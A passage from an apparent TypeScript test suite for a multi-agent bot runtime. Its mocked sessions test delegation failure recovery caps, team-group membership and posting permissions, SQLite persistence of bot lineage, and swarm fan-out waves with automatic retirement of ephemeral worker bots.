								const callId = `auto-redisp-${turnIdx}`;
								onFrame({
									type: "host_tool_call",
									id: callId,
									toolName: "dispatch_work",
									arguments: { to: "Worker1", goal: `Retry sales report attempt ${turnIdx}` },
								});
								void waitFor(() => sent.some(f => f.type === "host_tool_result" && f.id === callId)).then(() =>
									finishTurn(`Re-dispatched replacement task (${turnIdx}).`),
								);
								return;
							}
							finishTurn("Unexpected extra wake.");
						});
						return;
					}
					if (targetBot.id === worker1.id) {
						const attemptIdx = worker1Calls;
						worker1Calls += 1;
						const gate = worker1FailGates[attemptIdx]?.promise ?? Promise.resolve();
						void gate.then(() => {
							onFrame({
								type: "prompt_result",
								id,
								status: "failed",
								error: { message: `503 upstream failure #${attemptIdx + 1}`, retryable: false },
							});
						});
						return;
					}
					void worker2Gate.promise.then(() => {
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "Inventory ready" }] },
						});
						onFrame({ type: "prompt_result", id, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const rootRun = await runtime.sendMessage(chief.id, "Kick off parallel reports");
		await waitFor(() => store.getRun(rootRun.id)?.state === "succeeded");
		await waitFor(() => worker1Calls === 1);
		const delegationsInitial = store.listDelegations();
		const w1 = delegationsInitial.find(d => d.toBotId === worker1.id)!;
		const w2 = delegationsInitial.find(d => d.toBotId === worker2.id)!;
		expect(w1).toBeDefined();
		expect(w2).toBeDefined();

		// 1st failure (W1) while W2 is still running -> auto-wakes Chief (attempt 1/2) with W2 listed as remaining sibling!
		worker1FailGates[0]!.resolve();
		await waitFor(() => chiefPrompts.length === 2);
		expect(chiefPrompts[1]).toContain("[Delegation Failure Notice]");
		expect(chiefPrompts[1]).toContain(`#${w1.workRef}`);
		expect(chiefPrompts[1]).toContain("Worker1");
		expect(chiefPrompts[1]).toContain("Fetch sales report");
		expect(chiefPrompts[1]).toContain("503 upstream failure #1");
		expect(chiefPrompts[1]).toContain(`#${w2.workRef}`);
		expect(chiefPrompts[1]).toContain("Recovery attempt: 1/2");

		// Wait for Chief's 1st recovery run to dispatch replacement task #2 to Worker1, then fail it -> auto-wakes Chief (attempt 2/2).
		await waitFor(() => worker1Calls === 2);
		worker1FailGates[1]!.resolve();
		await waitFor(() => chiefPrompts.length === 3);
		expect(chiefPrompts[2]).toContain("[Delegation Failure Notice]");
		expect(chiefPrompts[2]).toContain("503 upstream failure #2");
		expect(chiefPrompts[2]).toContain("Recovery attempt: 2/2");

		// Wait for Chief's 2nd recovery run to dispatch replacement task #3 to Worker1, then fail it -> cap (2) reached, NO 3rd wake!
		await waitFor(() => worker1Calls === 3);
		worker1FailGates[2]!.resolve();
		await waitFor(
			() => store.listDelegations().filter(d => d.toBotId === worker1.id && d.state === "failed").length === 3,
		);
		await Bun.sleep(50);
		expect(chiefPrompts).toHaveLength(3);
		const wakeAudits = store.listAudit(chief.id).filter(a => a.action === "delegation.auto_recover_wake");
		expect(wakeAudits).toHaveLength(2);

		// Sibling W2 stayed alive throughout all recoveries and finishes cleanly.
		worker2Gate.resolve();
		await waitFor(() => store.listDelegations().find(d => d.workRef === w2.workRef)?.state === "done");
	});

	test("team-group collaboration: group-linked dispatch_work auto-adds member, injects <team-group>, auto-syncs done/failed outcomes, and enables passive member post_to_group", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			maxCachedSessions: 6,
			maxConcurrentBoots: 4,
		});
		const chief = store.createBot({ name: "Chief", isMain: true });
		const coder = store.createBot({ name: "Coder", role: "PR engineer", instructions: "" });
		const ledger = store.createBot({ name: "Ledger", role: "Finance tracker", instructions: "" });
		const hunter = store.createBot({
			name: "Hunter",
			role: "Scout",
			instructions: "",
			trustZone: "quarantined",
		});
		const outsider = store.createBot({ name: "Outsider", role: "Unrelated", instructions: "" });

		const hq = runtime.createGroup({
			name: "RTC Team HQ",
			memberIds: [chief.id, ledger.id],
			kind: "persistent",
			mode: "admin",
			notice: "Shared timeline for RTC team",
		});

		const workerPrompts = new Map<string, string[]>();
		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const hunterFailGate = Promise.withResolvers<void>();
		let chiefPromptCount = 0;

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-team-group.jsonl`;
			const sent: PromptFrame[] = [];
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent,
				closed: false,
				emit(frame: unknown) {
					onFrame(frame);
				},
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "abort") return;
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked in test" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						chiefPromptCount += 1;
						if (msg.includes("START_TEAM_MISSION")) {
							queueMicrotask(() => {
								onFrame({
									type: "host_tool_call",
									id: "r-tg-coder",
									toolName: "dispatch_work",
									arguments: {
										to: "Coder",
										goal: "REWORK_PRS",
										summary: "Rework PRs",
										group: "RTC Team HQ",
									},
								});
								onFrame({
									type: "host_tool_call",
									id: "r-tg-ledger",
									toolName: "dispatch_work",
									arguments: {
										to: "Ledger",
										goal: "BUILD_LEDGER",
										summary: "Build ledger",
										group: "RTC Team HQ",
									},
								});
								onFrame({
									type: "host_tool_call",
									id: "r-tg-hunter",
									toolName: "dispatch_work",
									arguments: {
										to: "Hunter",
										goal: "SCAN_FAIL",
										summary: "Scan bounties",
										group: "RTC Team HQ",
									},
								});
								void waitFor(
									() =>
										toolResults.has("r-tg-coder") &&
										toolResults.has("r-tg-ledger") &&
										toolResults.has("r-tg-hunter"),
								).then(() => {
									onFrame({
										type: "message_end",
										message: { role: "assistant", content: [{ type: "text", text: "Team dispatched." }] },
									});
									onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								});
							});
							return;
						}
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Acknowledged." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					const workerName = store.getBot(targetBot.id)?.name ?? targetBot.id;
					const list = workerPrompts.get(workerName) ?? [];
					list.push(msg);
					workerPrompts.set(workerName, list);

					if (msg.includes("REWORK_PRS")) {
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: {
									role: "assistant",
									content: [{ type: "text", text: "Reworked 3 PRs cleanly." }],
								},
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (msg.includes("BUILD_LEDGER")) {
						queueMicrotask(() => {
							onFrame({
								type: "host_tool_call",
								id: "r-ledger-read",
								toolName: "read_group",
								arguments: { group: "RTC Team HQ" },
							});
							onFrame({
								type: "host_tool_call",
								id: "r-ledger-bad",
								toolName: "post_to_group",
								arguments: { group: "RTC Team HQ", content: "Ping @Chief", trigger: "mentions" },
							});
							onFrame({
								type: "host_tool_call",
								id: "r-ledger-passive",
								toolName: "post_to_group",
								arguments: { group: "RTC Team HQ", content: "Ledger ready @Chief: 10 RTC paid." },
							});
							void waitFor(
								() =>
									toolResults.has("r-ledger-read") &&
									toolResults.has("r-ledger-bad") &&
									toolResults.has("r-ledger-passive"),
							).then(() => {
								onFrame({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: "Done." }] },
								});
								onFrame({ type: "prompt_result", id: promptId, status: "completed" });
							});
						});
						return;
					}
					if (msg.includes("SCAN_FAIL")) {
						void hunterFailGate.promise.then(() => {
							onFrame({
								type: "prompt_result",
								id: promptId,
								status: "failed",
								error: { message: "Scanner upstream 503", retryable: false },
							});
						});
						return;
					}
					if (msg.includes("OUTSIDER_TEST")) {
						queueMicrotask(() => {
							onFrame({
								type: "host_tool_call",
								id: "r-outsider-post",
								toolName: "post_to_group",
								arguments: { group: "RTC Team HQ", content: "Intruder post" },
							});
							void waitFor(() => toolResults.has("r-outsider-post")).then(() => {
								onFrame({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: "Done." }] },
								});
								onFrame({ type: "prompt_result", id: promptId, status: "completed" });
							});
						});
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const chiefRun = await runtime.sendMessage(chief.id, "START_TEAM_MISSION");
		await waitFor(() => store.getRun(chiefRun.id)?.state === "succeeded");
		await waitFor(() => {
			const dels = store.listDelegations();
			return (
				dels.find(d => d.toBotId === coder.id)?.state === "done" &&
				dels.find(d => d.toBotId === ledger.id)?.state === "done"
			);
		});
		hunterFailGate.resolve();
		await waitFor(() => store.listDelegations().find(d => d.toBotId === hunter.id)?.state === "failed");

		const refreshedHq = store.getGroup(hq.id)!;
		expect(refreshedHq.memberIds).toContain(coder.id);
		expect(refreshedHq.memberIds).toContain(hunter.id);
		expect(refreshedHq.memberIds).not.toContain(outsider.id);

		const dispCoder = JSON.parse(toolResults.get("r-tg-coder")!.text) as { groupId?: string; groupName?: string };
		expect(dispCoder.groupId).toBe(hq.id);
		expect(dispCoder.groupName).toBe("RTC Team HQ");
		expect(store.listDelegations().find(d => d.toBotId === coder.id)?.groupId).toBe(hq.id);

		expect(workerPrompts.get("Coder")?.[0]).toContain("<team-group>");
		expect(workerPrompts.get("Coder")?.[0]).toContain("post_to_group");
		expect(workerPrompts.get("Hunter")?.[0]).toContain("<team-group>");
		expect(workerPrompts.get("Hunter")?.[0]).not.toContain("post_to_group(");

		expect(toolResults.get("r-ledger-read")?.ok).toBe(true);
		expect(toolResults.get("r-ledger-bad")?.ok).toBe(false);
		expect(toolResults.get("r-ledger-bad")?.text).toContain("passive updates");
		expect(toolResults.get("r-ledger-passive")?.ok).toBe(true);
		const passiveRes = JSON.parse(toolResults.get("r-ledger-passive")!.text) as {
			trigger: string;
			triggered: unknown[];
		};
		expect(passiveRes.trigger).toBe("none");
		expect(passiveRes.triggered).toEqual([]);

		const groupMsgs = store.listGroupMessages(hq.id, 50);
		const coderMsgs = groupMsgs.filter(m => m.senderBotId === coder.id);
		expect(coderMsgs).toHaveLength(1);
		expect(coderMsgs[0]?.intent).toBe("result");
		expect(coderMsgs[0]?.content).toContain("Rework PRs");
		expect(coderMsgs[0]?.content).toContain("Reworked 3 PRs cleanly.");

		const ledgerMsgs = groupMsgs.filter(m => m.senderBotId === ledger.id);
		expect(ledgerMsgs).toHaveLength(2);
		const ledgerVisibleMsgs = ledgerMsgs.filter(m => m.intent === "visible");
		const ledgerResultMsgs = ledgerMsgs.filter(m => m.intent === "result");
		expect(ledgerVisibleMsgs).toHaveLength(1);
		expect(ledgerVisibleMsgs[0]?.content).toContain("Ledger ready @Chief: 10 RTC paid.");
		expect(ledgerResultMsgs).toHaveLength(1);
		expect(ledgerResultMsgs[0]?.content).toContain("Build ledger");
		expect(ledgerResultMsgs[0]?.content).toContain("Done.");

		const hunterMsgs = groupMsgs.filter(m => m.senderBotId === hunter.id);
		expect(hunterMsgs).toHaveLength(1);
		expect(hunterMsgs[0]?.intent).toBe("result");
		expect(hunterMsgs[0]?.content).toContain("⚠️");
		expect(hunterMsgs[0]?.content).toContain("Scanner upstream 503");

		expect(chiefPromptCount).toBeLessThanOrEqual(2);

		const outsiderRun = await runtime.sendMessage(outsider.id, "OUTSIDER_TEST");
		await waitFor(() => store.getRun(outsiderRun.id)?.state === "succeeded");
		expect(toolResults.get("r-outsider-post")?.ok).toBe(false);
		expect(toolResults.get("r-outsider-post")?.text).toContain("member");
	});

	test("Autonomous Fractal Swarm: SQLite lineage & ephemeral persistence survives reopen and updateBot", async () => {
		const dir = await fs.mkdtemp(path.join(os.tmpdir(), "omp-bot-swarm-store-"));
		const dbPath = path.join(dir, "bot.db");
		try {
			const store1 = new SqliteBotStore(dbPath);
			const chief = store1.createBot({ name: "Chief", isMain: true });
			const coder = store1.createBot({ name: "Coder", parentBotId: chief.id });
			const temp = store1.createBot({ name: "pr-fixer-1", parentBotId: coder.id, ephemeral: true });
			expect(chief.parentBotId).toBeUndefined();
			expect(chief.ephemeral).toBeUndefined();
			expect(coder.parentBotId).toBe(chief.id);
			expect(coder.ephemeral).toBeUndefined();
			expect(temp.parentBotId).toBe(coder.id);
			expect(temp.ephemeral).toBe(true);
			store1.close();

			const store2 = new SqliteBotStore(dbPath);
			expect(store2.getBot(coder.id)?.parentBotId).toBe(chief.id);
			expect(store2.getBot(temp.id)?.parentBotId).toBe(coder.id);
			expect(store2.getBot(temp.id)?.ephemeral).toBe(true);

			const promoted = store2.updateBot(temp.id, { ephemeral: false, parentBotId: chief.id });
			expect(promoted?.ephemeral).toBeUndefined();
			expect(promoted?.parentBotId).toBe(chief.id);
			expect(store2.getBot(temp.id)?.ephemeral).toBeUndefined();
			expect(store2.getBot(temp.id)?.parentBotId).toBe(chief.id);
			store2.close();
		} finally {
			await fs.rm(dir, { recursive: true, force: true });
		}
	});

	test("Autonomous Fractal Swarm: 3-tier Chief -> Coder -> swarm_fanout(3 parallel ephemeral PR workers, wake_all, auto_retire)", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			ephemeralRetireGraceMs: 60,
			swarmCoalesceMs: 20,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const coder = store.createBot({
			name: "Coder",
			role: "Software Engineer",
			parentBotId: chief.id,
			approvalMode: "executive-auto",
		});

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const coderPrompts: string[] = [];
		const prGates = [Promise.withResolvers<void>(), Promise.withResolvers<void>(), Promise.withResolvers<void>()];
		let activePrWorkers = 0;
		let maxConcurrentPrWorkers = 0;
		let prLaunchIdx = 0;

		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for fractal swarm condition.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						if (msg.includes("REWORK_3_PRS")) {
							queueMicrotask(() => {
								onFrame({
									type: "host_tool_call",
									id: "chief-to-coder",
									toolName: "dispatch_work",
									arguments: { to: "Coder", goal: "FANOUT_3_PRS", on_complete: "wake" },
								});
								void waitLong(() => toolResults.has("chief-to-coder")).then(() => {
									onFrame({
										type: "message_end",
										message: { role: "assistant", content: [{ type: "text", text: "Dispatched Coder." }] },
									});
									onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								});
							});
							return;
						}
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Chief noted wave." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === coder.id) {
						coderPrompts.push(msg);
						if (msg.includes("FANOUT_3_PRS")) {
							queueMicrotask(() => {
								onFrame({
									type: "host_tool_call",
									id: "coder-fanout",
									toolName: "swarm_fanout",
									arguments: {
										create_group_name: "PR Rework Squad",
										create_group_kind: "mission",
										on_complete: "wake_all",
										auto_retire: true,
										tasks: [
											{ name: "pr-fixer", role: "PR Worker", goal: "Fix PR #101", summary: "Fix PR #101" },
											{ name: "pr-fixer", role: "PR Worker", goal: "Fix PR #102", summary: "Fix PR #102" },
											{ name: "pr-fixer", role: "PR Worker", goal: "Fix PR #103", summary: "Fix PR #103" },
										],
									},
								});
								void waitLong(() => toolResults.has("coder-fanout")).then(() => {
									onFrame({
										type: "message_end",
										message: { role: "assistant", content: [{ type: "text", text: "Fan-out launched." }] },
									});
									onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								});
							});
							return;
						}
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Synthesized all 3 PRs." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					// Ephemeral PR sub-workers execute concurrently!
					const myIdx = prLaunchIdx;
					prLaunchIdx += 1;
					activePrWorkers += 1;
					maxConcurrentPrWorkers = Math.max(maxConcurrentPrWorkers, activePrWorkers);
					const gate = prGates[myIdx]?.promise ?? Promise.resolve();
					void gate.then(() => {
						activePrWorkers -= 1;
						onFrame({
							type: "message_end",
							message: {
								role: "assistant",
								content: [{ type: "text", text: `PR #${101 + myIdx} green and ready.` }],
							},
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const chiefRun = await runtime.sendMessage(chief.id, "REWORK_3_PRS");
		await waitLong(() => store.getRun(chiefRun.id)?.state === "succeeded");
		await waitLong(() => toolResults.has("coder-fanout"));
		expect(toolResults.get("coder-fanout")?.ok).toBe(true);

		const fanoutPayload = JSON.parse(toolResults.get("coder-fanout")!.text) as {
			ok: boolean;
			batchId: string;
			groupId: string;
			groupName: string;
			onComplete: string;
			spawnedBots: Array<{ id: string; name: string; ephemeral: boolean; parentBotId: string }>;
			dispatched: Array<{ workRef: string; toBotId: string; autoRetire: boolean }>;
		};
		expect(fanoutPayload.ok).toBe(true);
		expect(fanoutPayload.groupName).toBe("PR Rework Squad");
		expect(fanoutPayload.onComplete).toBe("wake_all");
		expect(fanoutPayload.spawnedBots.map(b => b.name)).toEqual(["pr-fixer", "pr-fixer-2", "pr-fixer-3"]);
		expect(fanoutPayload.spawnedBots.every(b => b.ephemeral && b.parentBotId === coder.id)).toBe(true);
		expect(fanoutPayload.dispatched.every(d => d.autoRetire)).toBe(true);

		// Wait until ALL 3 PR workers are running simultaneously!
		await waitLong(() => maxConcurrentPrWorkers === 3);
		expect(maxConcurrentPrWorkers).toBe(3);

		// Resolve first 2 workers: wake_all MUST hold while 3rd is still running!
		prGates[0]!.resolve();
		prGates[1]!.resolve();
		const prIds = fanoutPayload.spawnedBots.map(b => b.id);
		await waitLong(
			() =>
				supervisor.sessions.find(s => s.botId === prIds[0])?.closed === true &&
				supervisor.sessions.find(s => s.botId === prIds[1])?.closed === true,
		);
		await Bun.sleep(50);
		expect(coderPrompts).toHaveLength(1);

		// Resolve 3rd worker -> wake_all wakes Coder with [Swarm Wave Complete — 3 worker(s) settled]!
		prGates[2]!.resolve();
		await waitLong(() => coderPrompts.length === 2);
		expect(coderPrompts[1]).toContain("[Swarm Wave Complete — 3 worker(s) settled | wave 1/40]");
		expect(coderPrompts[1]).toContain("Team Group: PR Rework Squad");
		expect(coderPrompts[1]).toContain("PR #101 green and ready.");
		expect(coderPrompts[1]).toContain("PR #102 green and ready.");
		expect(coderPrompts[1]).toContain("PR #103 green and ready.");
		expect(store.listAudit(coder.id).some(a => a.action === "swarm.wave_wake")).toBe(true);

		// All 3 ephemeral PR workers are automatically retired after grace window while Chief & Coder remain!
		await waitLong(() => prIds.every(id => store.getBot(id) === null));
		expect(store.getBot(chief.id)).not.toBeNull();
		expect(store.getBot(coder.id)).not.toBeNull();
	});

	test("Autonomous Fractal Swarm: wake_each coalesces rapid completions + early failure without duplicate Layer 4 while slow sibling stays running", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			ephemeralRetireGraceMs: 500,
			swarmCoalesceMs: 70,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const chiefPrompts: string[] = [];
		const fast1Gate = Promise.withResolvers<void>();
		const fast2FailGate = Promise.withResolvers<void>();
		const slow3Gate = Promise.withResolvers<void>();

		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for wake_each condition.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						chiefPrompts.push(msg);
						if (msg.includes("START_WAKE_EACH")) {
							queueMicrotask(() => {
								onFrame({
									type: "host_tool_call",
									id: "chief-wake-each",
									toolName: "swarm_fanout",
									arguments: {
										on_complete: "wake_each",
										auto_retire: true,
										tasks: [
											{ name: "Fast1", goal: "FAST_OK" },
											{ name: "Fast2", goal: "FAST_FAIL" },
											{ name: "Slow3", goal: "SLOW_OK" },
										],
									},
								});
								void waitLong(() => toolResults.has("chief-wake-each")).then(() => {
									onFrame({
										type: "message_end",
										message: { role: "assistant", content: [{ type: "text", text: "Launched 3 tracks." }] },
									});
									onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								});
							});
							return;
						}
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Handled wave." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (msg.includes("FAST_OK")) {
						void fast1Gate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Fast1 complete" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (msg.includes("FAST_FAIL")) {
						void fast2FailGate.promise.then(() => {
							onFrame({
								type: "prompt_result",
								id: promptId,
								status: "failed",
								error: { message: "Fast2 transient 502", retryable: false },
							});
						});
						return;
					}
					if (msg.includes("SLOW_OK")) {
						void slow3Gate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Slow3 finished later" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const chiefRun = await runtime.sendMessage(chief.id, "START_WAKE_EACH");
		await waitLong(() => store.getRun(chiefRun.id)?.state === "succeeded");
		await waitLong(() => supervisor.sessions.length >= 4);

		// Settle Fast1 (done) and Fast2 (failed) rapidly while Slow3 stays running!
		fast1Gate.resolve();
		await Bun.sleep(10);
		fast2FailGate.resolve();

		await waitLong(() => chiefPrompts.length === 2);
		expect(chiefPrompts[1]).toContain("[Swarm Wave Update — 2 worker(s) settled | wave 1/40]");
		expect(chiefPrompts[1]).toContain("Fast1 complete");
		expect(chiefPrompts[1]).toContain("Fast2 transient 502");
		expect(chiefPrompts[1]).toContain("Still running in parallel (1)");
		expect(chiefPrompts[1]).toContain("Slow3: running");
		// Layer 4 MUST NOT emit a duplicate auto_recover_wake for Fast2!
		expect(store.listAudit(chief.id).some(a => a.action === "delegation.auto_recover_wake")).toBe(false);

		// Now finish Slow3 -> wave 2 fires!
		slow3Gate.resolve();
		await waitLong(() => chiefPrompts.length === 3);
		expect(chiefPrompts[2]).toContain("[Swarm Wave Update — 1 worker(s) settled | wave 2/40]");
		expect(chiefPrompts[2]).toContain("Slow3 finished later");
		expect(chiefPrompts[2]).toContain("Remaining active workers in this swarm: none.");
	});

	test("Autonomous Fractal Swarm: idle ephemeral reclamation at maxTotalBots & wait_work(mode='any' + timeout_sec)", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			maxTotalBots: 4,
			ephemeralRetireGraceMs: 60_000,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "smart-auto" });
		const coder = store.createBot({ name: "Coder", parentBotId: chief.id, approvalMode: "smart-auto" });
		const oldIdle = store.createBot({ name: "old-ephemeral", parentBotId: coder.id, ephemeral: true });
		await Bun.sleep(10);
		const busyEph = store.createBot({ name: "busy-ephemeral", parentBotId: coder.id, ephemeral: true });

		const busyGate = Promise.withResolvers<void>();
		const fastGate = Promise.withResolvers<void>();
		const slowGate = Promise.withResolvers<void>();
		const toolResults = new Map<string, { ok: boolean; text: string }>();

		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for reclamation / wait_work condition.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === busyEph.id) {
						void busyGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Busy done" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (msg.includes("FAST_JOB")) {
						void fastGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Fast finished" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
